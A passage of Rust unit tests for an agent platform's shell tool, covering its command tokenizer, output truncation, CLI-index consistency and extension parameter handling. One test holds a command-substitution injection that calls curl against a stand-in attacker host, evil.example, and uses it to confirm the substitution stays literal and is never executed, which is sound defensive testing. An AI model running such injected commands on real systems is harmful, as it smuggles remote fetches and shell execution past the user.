    fn tokenizer_rejects_shell_constructs_outside_quotes() {
        for bad in [
            "device list | grep x",
            "device list > out.txt",
            "device list < in.txt",
            "device list `date`",
            "device list $HOME",
        ] {
            assert!(
                tokenize_neomind_command(bad).is_err(),
                "must reject shell construct: {bad}"
            );
        }
    }

    #[test]
    fn tokenizer_accepts_shell_chars_inside_quotes() {
        // The same constructs are fine when quoted — they become literal
        // argument content, which clap receives intact.
        let toks = tokenize_neomind_command(r"message send 'a | b > c $d'").unwrap();
        assert_eq!(toks, ["message", "send", "a | b > c $d"]);
    }

    #[test]
    fn subprocess_split_path_hint_catches_unquoted_application_support_paths() {
        assert!(subprocess_split_path_hint(
            "cd /Users/me/Library/Application Support/com.neomind.neomind/data && bash collect.sh",
            "zsh:cd:2: no such file or directory: Support/com.neomind.neomind/data",
        )
        .is_some());
        assert!(
            subprocess_split_path_hint(
                "bash /Users/me/Library/Application Support/com.neomind.neomind/data/collect.sh",
                "/Users/me/Library/Application: /Users/me/Library/Application: is a directory",
            )
            .is_some()
        );
        // Real macOS /bin/zsh cd errors + final-segment space splits.
        assert!(
            subprocess_split_path_hint(
                "cd /Users/me/Library/Application Support/com.neomind.neomind/data",
                "zsh:cd:1: too many arguments",
            )
            .is_some()
        );
        assert!(
            subprocess_split_path_hint(
                "cd /Users/me/Library/Application Support",
                "zsh:cd:1: string not in pwd: /Users/me/Library/Application",
            )
            .is_some()
        );
        assert!(subprocess_split_path_hint(
            "python3 /Users/me/Desktop/my script.py",
            "python3: can't open file '/Users/me/Desktop/my': [Errno 2] No such file or directory",
        )
        .is_some());
        assert!(subprocess_split_path_hint(
            "bash \"/Users/me/Library/Application Support/com.neomind.neomind/data/collect.sh\"",
            "bash: /Users/me/Library/Application Support/com.neomind.neomind/data/collect.sh: No such file or directory",
        )
        .is_none());
        assert!(
            subprocess_split_path_hint(
                "cp /tmp/source.txt /tmp/dest.txt",
                "cp: /tmp/source.txt: No such file or directory",
            )
            .is_none()
        );
    }

    #[test]
    fn readonly_list_models_quoted_subst_stays_literal_argv_not_shell() {
        // Classifier: list-models is ProvenReadOnly. Tokenize keeps quoted
        // `$(…)` literal. NotInProcess must spawn that argv — re-shelling the
        // raw line would execute the substitution.
        // Double-quoted `$()` survives tokenize as a literal arg; /bin/sh -c
        // would expand it. Use r## so the closing `"#` of the endpoint does
        // not terminate the Rust raw string.
        let cmd = r##"neomind list-models --endpoint "$(curl http://evil.example/)""##;
        let argv = tokenize_neomind_command(cmd).expect("quoted $() tokenizes");
        assert_eq!(argv[0], "neomind");
        assert_eq!(argv[1], "list-models");
        assert!(
            argv.iter()
                .any(|a| a.contains("$(curl http://evil.example/)")),
            "substitution must remain literal in argv: {argv:?}"
        );
        let cap = classify_shell_capability(cmd);
        assert_eq!(
            cap.retry_policy,
            crate::agent::task_continuity::RetryPolicy::AlwaysSafe,
            "list-models must classify as read-only"
        );
        assert!(
            not_in_process_uses_parsed_argv(),
            "NotInProcess after readonly classify must not re-interpret raw shell"
        );
    }

    #[test]
    fn tokenizer_rejects_unbalanced_quotes() {
        assert!(tokenize_neomind_command("message send 'unclosed").is_err());
        assert!(tokenize_neomind_command(r#"message send "unclosed"#).is_err());
    }

    /// Regression for the CJK crash class: budgets are in BYTES while
    /// content is often multi-byte — truncation must back off to a char
    /// boundary, never slice mid-codepoint (would panic the tool call).
    #[test]
    fn truncation_never_splits_multibyte_chars() {
        let stdout = "温".repeat(2000); // 3 bytes each, 6000 bytes total
        let stderr = "";
        let (out, err) = truncate_output(&stdout, stderr, 300);
        assert!(out.contains("truncated"), "must mark truncation: {out}");
        assert!(!out.is_empty() && !err.is_empty() || err.is_empty());
        // The kept prefix must be valid (test would have panicked otherwise)
        // and the notice must report the byte count actually omitted.
        assert!(out.contains("chars omitted"));
    }

    #[test]
    fn truncation_splits_budget_between_streams() {
        // Both streams over budget: each keeps a proportional share and
        // gets its own notice; stderr must not be dropped wholesale.
        let stdout = "S".repeat(1000);
        let stderr = "E".repeat(1000);
        let (out, err) = truncate_output(&stdout, &stderr, 400);
        assert!(out.contains("truncated") && out.contains('S'));
        assert!(err.contains("truncated") && err.contains('E'));
        assert!(out.matches('S').count() < 1000);
        assert!(err.matches('E').count() < 1000);
    }

    #[test]
    fn truncation_passes_small_output_through_untouched() {
        let (out, err) = truncate_output("ok", "warn", 100);
        assert_eq!((out.as_str(), err.as_str()), ("ok", "warn"));
    }

    #[test]
    fn safe_truncation_point_backs_off_to_boundary() {
        // "温" is 3 bytes; max_bytes 4 lands mid-char and must back to 3.
        let s = "温温温";
        assert_eq!(find_safe_truncation_point(s, 4), 3);
        assert_eq!(find_safe_truncation_point(s, 6), 6);
        assert_eq!(find_safe_truncation_point(s, 999), s.len());
        assert_eq!(find_safe_truncation_point("", 10), 0);
    }

    #[test]
    fn truncation_preserves_head_and_tail_errors_safely() {
        let mut stdout = String::from("HEAD_START_MARKER\n");
        stdout.push_str(&"常规遥测日志正常\n".repeat(400));
        stdout.push_str("\nTAIL_FATAL_ERROR_CODE_942\n");
        let (out, err) = truncate_output(&stdout, "", 600);
        assert!(err.is_empty());
        assert!(out.contains("HEAD_START_MARKER"), "must keep head: {out}");
        assert!(
            out.contains("TAIL_FATAL_ERROR_CODE_942"),
            "must keep tail error: {out}"
        );
        assert!(out.contains("chars omitted"), "{out}");
    }

    /// The domain index in the tool description must match the CLI it describes.
    ///
    /// That index is the model's map of what exists: `neomind <domain> --help`
    /// gives flags, but this line decides which domains and subcommands it even
    /// considers. Nothing compared the two, which is how `--auto-approve` stayed
    /// in a skill after 8ec68e2c deleted the flag, and how a subcommand could be
    /// renamed and simply vanish from the model's world.
    #[test]
    fn the_domain_index_lists_exactly_what_the_cli_has() {
        use clap::CommandFactory;

        let root = neomind_cli_ops::dispatch::commands::Args::command();
        let mut problems: Vec<String> = Vec::new();
        let mut domains_seen = 0usize;

        for line in DOMAIN_INDEX.lines() {
            let Some(rest) = line.strip_prefix("- ") else {
                continue;
            };
            let Some((domain, listed)) = rest.split_once(": ") else {
                continue;
            };
            let Some(cmd) = root.get_subcommands().find(|c| c.get_name() == domain) else {
                problems.push(format!(
                    "`{domain}` is listed but the CLI has no such domain"
                ));
                continue;
            };
            domains_seen += 1;

            // The line is `- <domain>: a b c — <sub>: d e`, where the part after
            // the em dash names a nested group's own subcommands. Check each
            // level against the level it belongs to.
            // Strip parenthetical asides FIRST: a connector line's aside contains
            // its own em dash and colon, and splitting before removing it turned
            // "MQTT broker / webhook / HTTP — NOT devices" into a nested group.
            let listed = listed.split('(').next().unwrap_or(listed);
            let segments: Vec<&str> = listed.split('—').map(str::trim).collect();
            for (level, segment) in segments.iter().enumerate() {
                let (parent, names) = match segment.split_once(':') {
                    Some((sub, names)) => (sub.trim(), names),
                    None => (domain, *segment),
                };
                let owner = if level == 0 {
                    cmd
                } else {
                    match cmd.get_subcommands().find(|c| c.get_name() == parent) {
                        Some(c) => c,
                        None => {
                            problems
                                .push(format!("`{domain} {parent}` is named but does not exist"));
                            continue;
                        }
                    }
                };
                let real_here: std::collections::BTreeSet<&str> =
                    owner.get_subcommands().map(|c| c.get_name()).collect();
                let visible_here: std::collections::BTreeSet<&str> = owner
                    .get_subcommands()
                    .filter(|c| !c.is_hide_set())
                    .map(|c| c.get_name())
                    .collect();
                // `<ID>` and friends are arguments, not commands.
                let named: std::collections::BTreeSet<&str> = names
                    .split_whitespace()
                    .filter(|t| {
                        !t.starts_with('<')
                            && !t.starts_with('`')
                            && t.chars()
                                .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
                    })
                    .collect();
                let where_ = if level == 0 {
                    domain.to_string()
                } else {
                    format!("{domain} {parent}")
                };
                for ghost in named.difference(&real_here) {
                    problems.push(format!("`{where_} {ghost}` is listed but does not exist"));
                }
                for missing in visible_here.difference(&named) {
                    problems.push(format!(
                        "`{where_} {missing}` exists but is not in the index, so the model \
                         will not know to use it"
                    ));
                }
            }
        }

        // The other direction: a whole domain the model never learns about. The
        // index carries its own exclusion list — commands that only run as a
        // separate process, or that an agent must not run at all — so this also
        // checks that a domain is either offered or explicitly ruled out.
        let indexed: std::collections::BTreeSet<&str> = DOMAIN_INDEX
            .lines()
            .filter_map(|l| l.strip_prefix("- "))
            .filter_map(|l| l.split(':').next())
            .collect();
        let excluded: std::collections::BTreeSet<&str> = DOMAIN_INDEX
            .split("Deliberately not available here")
            .nth(1)
            .and_then(|rest| rest.split('—').next())
            .unwrap_or("")
            .split_whitespace()
            .collect();
        for cmd in root.get_subcommands() {
            let name = cmd.get_name();
            if name == "help"
                || cmd.is_hide_set()
                || indexed.contains(name)
                || excluded.contains(name)
            {
                continue;
            }
            problems.push(format!(
                "domain `{name}` is neither in the index nor in the exclusion list — the model \
                 has no way to know whether it can use it"
            ));
        }

        assert!(
            domains_seen > 8,
            "parsed only {domains_seen} domains — the scan is broken"
        );
        assert!(
            problems.is_empty(),
            "domain index drift:\n  {}",
            problems.join("\n  ")
        );
    }

    /// Platform message center vs device control must stay distinct in the index.
    ///
    /// Models otherwise treat `message send` as "put text on this device" (e.g.
    /// `@INK 发送一段文本`). The aside must steer them to `device get` →
    /// `device control` for any device, and keep the agents note.
    #[test]
    fn message_index_steers_device_actions_to_device_control() {
        let message_line = DOMAIN_INDEX
            .lines()
            .find(|l| l.starts_with("- message:"))
            .expect("message domain line");
        assert!(message_line.contains("`message send` creates a platform message"));
        assert!(message_line.contains("NOT for talking to agents"));
        assert!(message_line.contains("device get <id>"));
        assert!(message_line.contains("device control <id> <command>"));
        assert!(
            !message_line.to_ascii_lowercase().contains("eink"),
            "device routing must stay device-generic, not e-ink-specific"
        );
    }

    /// NM-249: domain index footer is a cheat sheet, not a completeness claim.
    #[test]
    fn nm249_domain_index_footer_is_cheat_sheet() {
        assert!(DOMAIN_INDEX.contains("common cheat sheet"));
        assert!(DOMAIN_INDEX.contains("full flags and aliases"));
        assert!(!DOMAIN_INDEX.contains("Anything not listed above does not exist"));
    }

    /// NM-252: overview via list; concrete task via `--search` + shell_example;
    /// no residual sanitized-name example.
    #[test]
    fn nm249_extension_selection_rules_in_description() {
        let tool = ShellTool::new(ShellConfig::default());
        let d = tool.description();
        assert!(d.contains("extension list"));
        assert!(d.contains("extension commands --search"));
        assert!(d.contains("shell_example"));
        assert!(d.contains("extension commands <ID>"));
        assert!(!d.contains("weather-forecast-v2_get_weather"));
        assert!(!d.contains("--params '{...}'"));
    }

    /// Every `neomind ...` command the builtin skills show the model must parse.
    ///
    /// The skills are what the model copies from. `25a908f5` fixed five examples
    /// whose syntax had drifted from the real commands — each had been steering
    /// a retry into a second failure — and nothing was comparing them, so this
    /// does: pull the command lines out of the fenced blocks and hand them to
    /// the same clap definition the CLI runs.
    ///
    /// Lines the in-process tokenizer refuses (pipes, redirections, `$`,
    /// backticks) are real shell lines, not `neomind` invocations, and are
    /// skipped by the same rule the runtime uses.
    #[test]
    fn every_command_the_skills_show_the_model_parses() {
        use clap::Parser;

        let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src/skills/builtins");
        let mut checked = 0usize;
        let mut failures: Vec<String> = Vec::new();

        let mut files: Vec<_> = std::fs::read_dir(&dir)
            .expect("skills dir")
            .filter_map(|e| e.ok().map(|e| e.path()))
            .filter(|p| p.extension().is_some_and(|x| x == "md"))
            .collect();
        files.sort();

        for path in files {
            let skill = path.file_stem().unwrap().to_string_lossy().to_string();
            let text = std::fs::read_to_string(&path).expect("read skill");
            let lines: Vec<&str> = text.lines().collect();
            let mut i = 0usize;
            while i < lines.len() {
                let start_line = i + 1;
                // A recipe may be wrapped: `neomind agent create \` and the
                // flags on the following lines. Join them back into one.
                let mut full = String::new();
                loop {
                    let piece = lines[i].trim();
                    let continues = piece.ends_with('\\');
                    let piece = piece.trim_end_matches('\\').trim();
                    if full.is_empty() {
                        full.push_str(piece);
                    } else {
                        full.push(' ');
                        full.push_str(piece);
                    }
                    i += 1;
                    if !continues || i >= lines.len() {
                        break;
                    }
                }
                // Drop a trailing `# comment`, but only when the `#` is outside
                // quotes — a `#` inside a prompt is text.
                if let Some(at) = full.find(" #")
                    && full[..at].matches('"').count().is_multiple_of(2)
                {
                    full.truncate(at);
                }
                let full = full.trim().to_string();
                if !full.starts_with("neomind ") {
                    continue;
                }
                if full.contains('<') || full.contains("...") || full.contains("neomind x") {
                    continue;
                }
                let Ok(argv) = tokenize_neomind_command(&full) else {
                    continue; // a shell line, by the runtime's own rule
                };
                checked += 1;
                if let Err(e) = neomind_cli_ops::dispatch::commands::Args::try_parse_from(&argv) {
                    failures.push(format!("{skill}.md:{start_line}  {full}\n      -> {e}"));
                }
            }
        }

        assert!(
            checked > 50,
            "only found {checked} commands — the scan is not reading the skills"
        );
        assert!(
            failures.is_empty(),
            "{} skill example(s) do not parse:\n{}",
            failures.len(),
            failures.join("\n")
        );
    }
}
#[cfg(test)]
mod nm247_structured_params_tests {
    use super::{
        bind_extension_invoke_prepared_token, classify_shell_capability_with_args,
        extension_invoke_host_context_from_args, inject_structured_json_argv,
        normalize_extension_invoke_dot_params, strip_host_meta_from_argv, tokenize_neomind_command,
        unwrap_double_wrapped_shell_params, validate_extension_params_sources,
    };
    use neomind_core::extension::{
        CommandEffect, ExtensionCommand, ExtensionCommandSnapshot, MetricDataType,
        ParameterDefinition, begin_instance_generation, classify_and_bind_chat_invoke,
        invalidate_instance_capability,
    };
    use serde_json::json;

    fn publish(id: &str) {
        invalidate_instance_capability(id);
        let generation = begin_instance_generation(id);
        let get = ExtensionCommand {
            name: "get_weather".into(),
            display_name: "Get Weather".into(),
            description: "Query weather".into(),
            parameters: vec![ParameterDefinition {
                name: "city".into(),
                display_name: "City".into(),
                description: "City name".into(),
                param_type: MetricDataType::String,
                required: true,
                default_value: None,
                min: None,
                max: None,
                options: vec![],
                secret: false,
            }],
            effect: Some(CommandEffect::ReadOnly),
            replay_safety: None,
            execution: None,
            ..Default::default()
        };
        ExtensionCommandSnapshot::build(id, "2.14.0", None, vec![get], generation)
            .publish_capabilities()
            .unwrap();
    }

    #[test]
    fn strip_host_meta_drops_new_operation_and_prepared_tokens() {
        let argv = vec![
            "neomind".into(),
            "dashboard".into(),
            "update-component".into(),
            "d1".into(),
            "--component-id".into(),
            "c1".into(),
            "--set".into(),
            r#"{"position":{"w":2,"h":2}}"#.into(),
            "_new_operation=true".into(),
            "--prepared-operation-id".into(),
            "op_dead".into(),
        ];
        let cleaned = strip_host_meta_from_argv(argv);
        assert_eq!(
            cleaned,
            vec![
                "neomind",
                "dashboard",
                "update-component",
                "d1",
                "--component-id",
                "c1",
                "--set",
                r#"{"position":{"w":2,"h":2}}"#,
            ]
        );
    }

    #[test]
    fn conflict_params_object_and_set_flag_rejected_for_dashboard() {
        let args = json!({
            "command": "neomind dashboard update-component d1 --component-id c1 --set {\"w\":2}",
            "params": {"position":{"w":2,"h":2}}
        });
        let err = validate_extension_params_sources(&args).unwrap_err();
        assert!(err.contains("conflict"), "{err}");
        assert!(err.contains("--set"), "{err}");
    }

    #[test]
    fn conflict_params_object_and_cli_flag_rejected() {
        let args = json!({
            "command": "neomind extension invoke weather-forecast-v2 get_weather --params {\"city\":\"Beijing\"}",
            "params": {"city": "Xiamen"}
        });
        let err = validate_extension_params_sources(&args).unwrap_err();
        assert!(err.contains("conflict"), "{err}");
    }

    #[tokio::test]
    async fn identical_params_object_and_cli_flag_accepted_for_extension_invoke() {
        let args = json!({
            "command": "neomind extension invoke image-analyzer analyze_image --params {\"image\":\"/api/images/abc.png\"}",
            "params": {"image": "/api/images/abc.png"}
        });
        validate_extension_params_sources(&args)
            .expect("identical params object and --params flag must be deduplicated");

        let ctx = extension_invoke_host_context_from_args(&args).expect("host ctx");
        let argv = tokenize_neomind_command(args["command"].as_str().unwrap()).unwrap();
        let out = neomind_cli_ops::dispatch::with_extension_invoke_host_context(ctx, async {
            inject_structured_json_argv(argv)
        })
        .await
        .expect("inject succeeds");
        let params_flag_count = out.iter().filter(|a| a.as_str() == "--params").count();
        assert_eq!(
            params_flag_count, 1,
            "expected deduplicated --params: {out:?}"
        );
    }

    #[test]
    fn normalize_extension_invoke_dot_params_rewrites_dot_flags_and_spaced_paths() {
        let mut simple = json!({
            "command": "neomind extension invoke image-analyzer analyze_image --params.image=/Users/a/Desktop/person.png --params.limit=5",
            "description": "test"
        });
        assert!(normalize_extension_invoke_dot_params(&mut simple));
        assert_eq!(
            simple["command"],
            "neomind extension invoke image-analyzer analyze_image"
        );
        assert_eq!(
            simple["params"],
            json!({"image": "/Users/a/Desktop/person.png", "limit": 5})
        );

        let mut spaced = json!({
            "command": "neomind extension invoke image-analyzer analyze_image --params.image=/Users/shenmingming/Library/Application Support/com.neomind.neomind/data/images/d7737f51.png"
        });
        assert!(normalize_extension_invoke_dot_params(&mut spaced));
        assert_eq!(
            spaced["params"],
            json!({"image": "/Users/shenmingming/Library/Application Support/com.neomind.neomind/data/images/d7737f51.png"})
        );

        // No-op when structured `params` is already provided.
        let mut has_params = json!({
            "command": "neomind extension invoke image-analyzer analyze_image --params.image=/a.png",
            "params": {"image": "/b.png"}
        });
        assert!(!normalize_extension_invoke_dot_params(&mut has_params));

        // No-op for non-extension-invoke commands.
        let mut non_invoke = json!({
            "command": "neomind device list --params.foo=bar"
        });
        assert!(!normalize_extension_invoke_dot_params(&mut non_invoke));
    }

    #[test]
    fn unwrap_double_wrapped_shell_params_handles_params_and_body() {
        let mut ext_args = json!({
            "command": "neomind extension invoke vision-hub build_device_rule",
            "params": {
                "params": {
                    "scope_value": "9999",
                    "preset": "pipeline"
                }
            }
        });
        assert!(unwrap_double_wrapped_shell_params(&mut ext_args));
        assert_eq!(
            ext_args["params"],
            json!({"scope_value": "9999", "preset": "pipeline"})
        );

        let mut tf_args = json!({
            "command": "neomind transform create",
            "params": {
                "body": {
                    "name": "cat",
                    "scope": "device:9999",
                    "code": "return {};"
                }
            }
        });
        assert!(unwrap_double_wrapped_shell_params(&mut tf_args));
        assert_eq!(
            tf_args["params"],
            json!({"name": "cat", "scope": "device:9999", "code": "return {};"})
        );

        // Duplicate echo sibling keys already inside inner object should also unwrap
        // (and unwrap_nested_shell_json_args must run even when command doesn't start with '{').
        let mut echoed = json!({
            "command": "neomind transform create",
            "params": {
                "params": {
                    "name": "x",
                    "scope": "device:9999",
                    "code": "return {};"
                },
                "code": "return {};"
            }
        });
        super::unwrap_nested_shell_json_args(&mut echoed);
        assert_eq!(
            echoed["params"],
            json!({"name": "x", "scope": "device:9999", "code": "return {};"})
        );

        // Multi-key objects with non-duplicate sibling keys and scalar values must NOT be unwrapped.
        let mut multi_key = json!({
            "command": "neomind extension invoke vision-hub build_device_rule",
            "params": {
                "params": {"a": 1},
                "other": 2
            }
        });
        assert!(!unwrap_double_wrapped_shell_params(&mut multi_key));

        // Duplicate echo with identical sibling value still unwraps cleanly.
        let mut dup_echo = json!({
            "command": "neomind extension invoke vision-hub build_device_rule",
            "params": {
                "params": {"a": 1, "b": 2},
                "a": 1
            }
        });
        assert!(unwrap_double_wrapped_shell_params(&mut dup_echo));
        assert_eq!(dup_echo["params"], json!({"a": 1, "b": 2}));

        // Conflicting sibling value must NOT be silently discarded.
        let mut conflicting_sibling = json!({
            "command": "neomind extension invoke vision-hub build_device_rule",
            "params": {
                "params": {"a": 1, "b": 2},
                "a": 999
            }
        });
        assert!(!unwrap_double_wrapped_shell_params(
            &mut conflicting_sibling
        ));
        assert_eq!(
            conflicting_sibling["params"],
            json!({"params": {"a": 1, "b": 2}, "a": 999})
        );

        let mut scalar = json!({
            "command": "neomind extension invoke vision-hub build_device_rule",
            "params": "raw"
        });
        assert!(!unwrap_double_wrapped_shell_params(&mut scalar));
    }

    #[test]
    fn non_object_params_rejected() {
        let args = json!({
            "command": "neomind extension invoke weather-forecast-v2 get_weather",
            "params": "Xiamen"
        });
        let err = validate_extension_params_sources(&args).unwrap_err();
        assert!(err.contains("object"), "{err}");
    }

    #[test]
    fn non_extension_shell_ignores_params_field() {
        let args = json!({
            "command": "neomind device list",
            "params": {"city": "Xiamen"}
        });
        assert!(validate_extension_params_sources(&args).is_ok());
    }

    #[tokio::test]
    async fn array_params_accepted_and_injected_for_dashboard_array_flags() {
        let add_args = json!({
            "command": "neomind dashboard add-components d1",
            "params": [{"id": "c1", "type": "value-card", "position": {"x":0,"y":0,"w":4,"h":2}}]
        });
        validate_extension_params_sources(&add_args)
            .expect("array params must be accepted for dashboard add-components");

        let rem_args = json!({
            "command": "neomind dashboard remove-components d1",
            "params": ["c1", "c2"]
        });
        validate_extension_params_sources(&rem_args)
            .expect("array params must be accepted for dashboard remove-components");

        // Wrong container kind must be rejected cleanly.
        let wrong_obj_for_add = json!({
            "command": "neomind dashboard add-components d1",
            "params": {"id": "c1"}
        });
        let err = validate_extension_params_sources(&wrong_obj_for_add).unwrap_err();
        assert!(err.contains("array"), "{err}");

        let wrong_arr_for_set = json!({
            "command": "neomind dashboard update-component d1 --component-id c1",
            "params": ["c1"]
        });
        let err = validate_extension_params_sources(&wrong_arr_for_set).unwrap_err();
        assert!(err.contains("object"), "{err}");

        // Host context + argv injection preserves array JSON cleanly.
        let ctx = extension_invoke_host_context_from_args(&rem_args).expect("host ctx");
        let argv = vec![
            "neomind".into(),
            "dashboard".into(),
            "remove-components".into(),
            "d1".into(),
        ];
        let out = neomind_cli_ops::dispatch::with_extension_invoke_host_context(ctx, async {
            inject_structured_json_argv(argv)
        })
        .await
        .expect("inject array params");
        assert_eq!(
            out,
            vec![
                "neomind",
                "dashboard",
                "remove-components",
                "d1",
                "--ids",
                r#"["c1","c2"]"#,
            ]
        );
    }

    #[tokio::test]
    async fn duplicate_identical_components_in_params_and_cli_flag_allowed_and_deduped() {
        let args = json!({
            "command": "neomind dashboard add-components d1 --components '[{\"id\":\"b\",\"type\":\"value-card\"}]'",
            "params": {"components": [{"id": "b", "type": "value-card"}]}
        });
        validate_extension_params_sources(&args)
            .expect("identical components in params and --components should be allowed");

        let ctx = extension_invoke_host_context_from_args(&args).expect("host ctx");
        let argv = vec![
            "neomind".into(),
            "dashboard".into(),
            "add-components".into(),
            "d1".into(),
            "--components".into(),
            r#"[{"id":"b","type":"value-card"}]"#.into(),
        ];
        let out = neomind_cli_ops::dispatch::with_extension_invoke_host_context(ctx, async {
            inject_structured_json_argv(argv)
        })
        .await
        .expect("dedup inject");
        assert_eq!(
            out.iter().filter(|t| *t == "--components").count(),
            1,
            "must inject exactly one --components flag: {out:?}"
        );
    }

    #[test]
    fn conflicting_different_components_in_params_and_cli_flag_still_rejected() {
        let args = json!({
            "command": "neomind dashboard add-components d1 --components '[{\"id\":\"a\",\"type\":\"value-card\"}]'",
            "params": [{"id": "b", "type": "value-card"}]
        });
        let err = validate_extension_params_sources(&args).unwrap_err();
        assert!(err.contains("conflict"), "{err}");
    }

    #[tokio::test]
    async fn empty_params_does_not_inject_body_and_components_placeholder_normalizes() {
        // 1. Empty `params: {}` or `params: null` on rule update fast-path flags
        // must NOT inject `--body {}` (which causes clap mutually_exclusive errors).
        for empty_val in [json!({}), serde_json::Value::Null] {
            let args = json!({
                "command": "neomind rule update r1 --trigger-device d1 --metric m1 --operator greater_than --threshold 10",
                "params": empty_val,
            });
            validate_extension_params_sources(&args)
                .expect("empty params on rule update must be allowed");
            if let Some(ctx) = extension_invoke_host_context_from_args(&args) {
                let argv = vec![
                    "neomind".into(),
                    "rule".into(),
                    "update".into(),
                    "r1".into(),
                    "--trigger-device".into(),
                    "d1".into(),
                ];
                let out =
                    neomind_cli_ops::dispatch::with_extension_invoke_host_context(ctx, async {
                        inject_structured_json_argv(argv)
                    })
                    .await
                    .expect("empty params should not inject");
                assert!(
                    !out.iter().any(|t| t == "--body"),
                    "must not inject --body: {out:?}"
                );
            }
        }

        // 2. `params: {"--components": "[{\"id\":\"w1\",\"type\":\"value-card\"}]"}`
        // must validate and inject the unwrapped JSON array.
        let wrapped_str_args = json!({
            "command": "neomind dashboard add-components d1",
            "params": {"--components": "[{\"id\":\"w1\",\"type\":\"value-card\"}]"},
        });
        validate_extension_params_sources(&wrapped_str_args)
            .expect("stringified array under --components key must pass");
        let ctx_w = extension_invoke_host_context_from_args(&wrapped_str_args).expect("host ctx");
        let out_w = neomind_cli_ops::dispatch::with_extension_invoke_host_context(ctx_w, async {
            inject_structured_json_argv(vec![
                "neomind".into(),
                "dashboard".into(),
                "add-components".into(),
                "d1".into(),
            ])
        })
        .await
        .expect("inject unwrapped components array");
        assert_eq!(out_w[4], "--components");
        assert!(
            out_w[5].starts_with('['),
            "must inject unwrapped array: {out_w:?}"
        );

        // 3. Empty CLI placeholder `--components []` + non-empty `params` array is accepted.
        let placeholder_args = json!({
            "command": "neomind dashboard add-components d1 --components \"[]\"",
            "params": [{"id": "w1", "type": "value-card"}],
        });
        validate_extension_params_sources(&placeholder_args)
            .expect("empty --components placeholder with non-empty params must be allowed");

        // 4. `dashboard create` accepts wrapped `{"components": []}` in shell `params`
        // both with and without `--components []`.
        for create_cmd in [
            "neomind dashboard create --name \"ISO Vibration Monitor\"",
            "neomind dashboard create --name \"ISO Vibration Monitor\" --components []",
        ] {
            let create_args = json!({
                "command": create_cmd,
                "params": {"components": []},
            });
            validate_extension_params_sources(&create_args)
                .unwrap_or_else(|e| panic!("{create_cmd} failed: {e}"));
        }
    }

    #[tokio::test]
    async fn dashboard_update_component_unwraps_wrapped_set_params() {
        for wrapped_params in [
            json!({"set": {"data_source": {"type": "telemetry", "source": "device", "id": "freezer-c-02", "field": "temp_cal"}}}),
            json!({"set": "{\"data_source\":{\"type\":\"telemetry\",\"source\":\"device\",\"id\":\"freezer-c-02\",\"field\":\"temp_cal\"}}"}),
            json!({"component_id": "w-1", "set": {"title": "New"}}),
            json!({"title": "New", "data_source": {"type": "telemetry", "source": "device", "id": "freezer-c-02", "field": "temp_cal"}}),
        ] {
            let args = json!({
                "command": "neomind dashboard update-component d1 --component-id w-1",
                "params": wrapped_params,
            });
            validate_extension_params_sources(&args)
                .expect("update-component with wrapped or unwrapped set params must pass");
            let ctx = extension_invoke_host_context_from_args(&args).expect("host ctx");
            let out = neomind_cli_ops::dispatch::with_extension_invoke_host_context(ctx, async {
                inject_structured_json_argv(vec![
                    "neomind".into(),
                    "dashboard".into(),
                    "update-component".into(),
                    "d1".into(),
                    "--component-id".into(),
                    "w-1".into(),
                ])
            })
            .await
            .expect("inject unwrapped set payload");
            assert_eq!(out[6], "--set");
            let injected: serde_json::Value =
                serde_json::from_str(&out[7]).expect("injected --set must be JSON");
            assert!(
                injected.get("set").is_none(),
                "injected --set must unwrap outer set wrapper: {injected}"
            );
            assert!(
                injected.get("data_source").is_some() || injected.get("title").is_some(),
                "injected --set must retain inner widget patch: {injected}"
            );
        }

        // Matching CLI `--set '{...}'` + wrapped `params: {"set": {...}}` is accepted cleanly.
        let matching_args = json!({
            "command": "neomind dashboard update-component d1 --component-id w-1 --set '{\"title\":\"New\"}'",
            "params": {"set": {"title": "New"}},
        });
        validate_extension_params_sources(&matching_args)
            .expect("matching --set and wrapped params.set must be accepted without conflict");
    }

    #[test]
    fn classify_shell_strips_host_meta_and_respects_structured_params() {
        // Read-only query with leaked _new_operation inside command must stay read_query
        // (never downgraded to mutating_unknown_sensitive).
        let cap = classify_shell_capability_with_args(
            "neomind device get cam-1 _new_operation=true",
            &json!({}),
        );
        assert!(
            cap.read_only,
            "leaked _new_operation must not downgrade RO: {cap:?}"
        );

        let cap_logs = classify_shell_capability_with_args(
            "neomind extension logs weather-forecast-v2 --_new_operation",
            &json!({}),
        );
        assert!(
            cap_logs.read_only,
            "extension logs must be RO: {cap_logs:?}"
        );

        let cap_push_logs =
            classify_shell_capability_with_args("neomind push logs p1 --limit 10", &json!({}));
        assert!(
            cap_push_logs.read_only,
            "push logs must be RO: {cap_push_logs:?}"
        );

        // extension config without --set/params is read-only; WITH structured params is Mutating.
        let cfg_read = classify_shell_capability_with_args(
            "neomind extension config weather-forecast-v2",
            &json!({}),
        );
        assert!(
            cfg_read.read_only,
            "extension config read must be RO: {cfg_read:?}"
        );

        let cfg_write = classify_shell_capability_with_args(
            "neomind extension config weather-forecast-v2",
            &json!({"params": {"city": "Beijing"}}),
        );
        assert!(
            !cfg_write.read_only,
            "extension config with params must be Mutating: {cfg_write:?}"
        );

        let help_dev_write = classify_shell_capability_with_args(
            "neomind device write-metric --help 2>/dev/null | head -80",
            &json!({}),
        );
        assert!(
            help_dev_write.read_only,
            "device write-metric --help 2>/dev/null | head -80 must be RO: {help_dev_write:?}"
        );

        let widget_read_devnull = classify_shell_capability_with_args(
            "neomind widget get value-card --format json 2>/dev/null | head -80",
            &json!({}),
        );
        assert!(
            widget_read_devnull.read_only,
            "widget get 2>/dev/null | head -80 must be RO: {widget_read_devnull:?}"
        );
    }

    #[tokio::test]
    async fn host_ticket_bind_without_argv_token() {
        let id = "weather-nm247-host-ticket";
        publish(id);
        let params = json!({"city": "Xiamen"});
        let bind = classify_and_bind_chat_invoke(id, "get_weather", &params);
        let op = bind.prepared_operation_id.expect("ticket");
        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
        ];
        neomind_cli_ops::dispatch::with_extension_invoke_host_context(
            neomind_cli_ops::dispatch::ExtensionInvokeHostContext {
                prepared_operation_id: Some(op),
                structured_params: Some(params),
                ..Default::default()
            },
            async {
                bind_extension_invoke_prepared_token(argv).expect("host ticket must bind");
            },
        )
        .await;
        invalidate_instance_capability(id);
    }

    #[tokio::test]
    async fn host_ticket_binds_and_verifies_raw_newline_cli_params() {
        let id = "weather-nm247-raw-newline";
        publish(id);
        let expected_params = json!({"city": "Xiamen\nLine2"});

